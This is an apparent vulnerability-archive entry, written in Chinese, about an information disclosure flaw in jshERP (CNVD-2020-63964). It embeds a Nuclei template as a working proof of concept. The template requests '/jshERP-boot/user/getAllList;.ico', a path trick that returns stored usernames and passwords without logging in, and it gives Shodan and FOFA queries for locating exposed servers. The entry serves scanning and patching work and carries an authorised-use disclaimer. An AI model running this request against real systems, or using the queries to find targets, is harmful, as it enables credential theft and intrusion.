---
title: 'CNVD-2020-63964: jshERP - Information Disclosure'
cve: ''
severity: 高危
type: ''
vendor: jishenghua
product: jshERP
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2020/CNVD-2020-63964.yaml
biupoc_url: https://poc.biu.life/ti/9nxJl-uSSwC0IL3fJ4aKUocMOi_nHBJPo2KARUjihx1LFGEItpympbU6WipwhpsfG11b9dRRm-snwa25BjmikhnwLgVfNJAX
references:
- https://zhuanlan.zhihu.com/p/637697219
- https://avd.aliyun.com/detail?id=AVD-2021-699045
- https://github.com/projectdiscovery/nuclei-templates/issues/7545
- https://github.com/h0ny/jshERP-exploit
- https://blog.csdn.net/qq_36618918/article/details/135152304
- https://www.youtube.com/watch?v=76F2e1d3_rA
---

# CNVD-2020-63964: jshERP - Information Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9nxJl-uSSwC0IL3fJ4aKUocMOi_nHBJPo2KARUjihx1LFGEItpympbU6WipwhpsfG11b9dRRm-snwa25BjmikhnwLgVfNJAX) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：jshERP
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

jshERP that can reveal sensitive information including system credentials without credentials.

## PoC

```yaml
id: CNVD-2020-63964

info:
  name: jshERP - Information Disclosure
  author: brucelsone
  severity: high
  description: |
    jshERP that can reveal sensitive information including system credentials without credentials.
  reference:
    - https://cn-sec.com/archives/1798444.html
  classification:
    cpe: cpe:2.3:a:jishenghua:jsherp:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    vendor: jishenghua
    product: jsherp
    shodan-query: http.favicon.hash:-1298131932
    fofa-query: jshERP-boot
  tags: cnvd,cnvd2020,jsherp,disclosure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/jshERP-boot/user/getAllList;.ico"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - '"username":'
          - '"loginName":'
          - '"password":'
        condition: and

      - type: word
        part: header
        words:
          - "application/json"

      - type: status
        status:
          - 200
# digest: 4a0a0047304502206a91575b65731323746b5d8065473e6ea03b9932ba4b1f099afae9813052178d022100b6241d7329741ae9075318a53acd93bec05285d5c004e29ea9026283f7dc5122:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnvd-2020-63964-jsherp-information-disclosure.yaml`](../../pocs/2025/2025_cnvd-2020-63964-jsherp-information-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2020/CNVD-2020-63964.yaml
- https://zhuanlan.zhihu.com/p/637697219
- https://avd.aliyun.com/detail?id=AVD-2021-699045
- https://github.com/projectdiscovery/nuclei-templates/issues/7545
- https://github.com/h0ny/jshERP-exploit
- https://blog.csdn.net/qq_36618918/article/details/135152304
- https://www.youtube.com/watch?v=76F2e1d3_rA
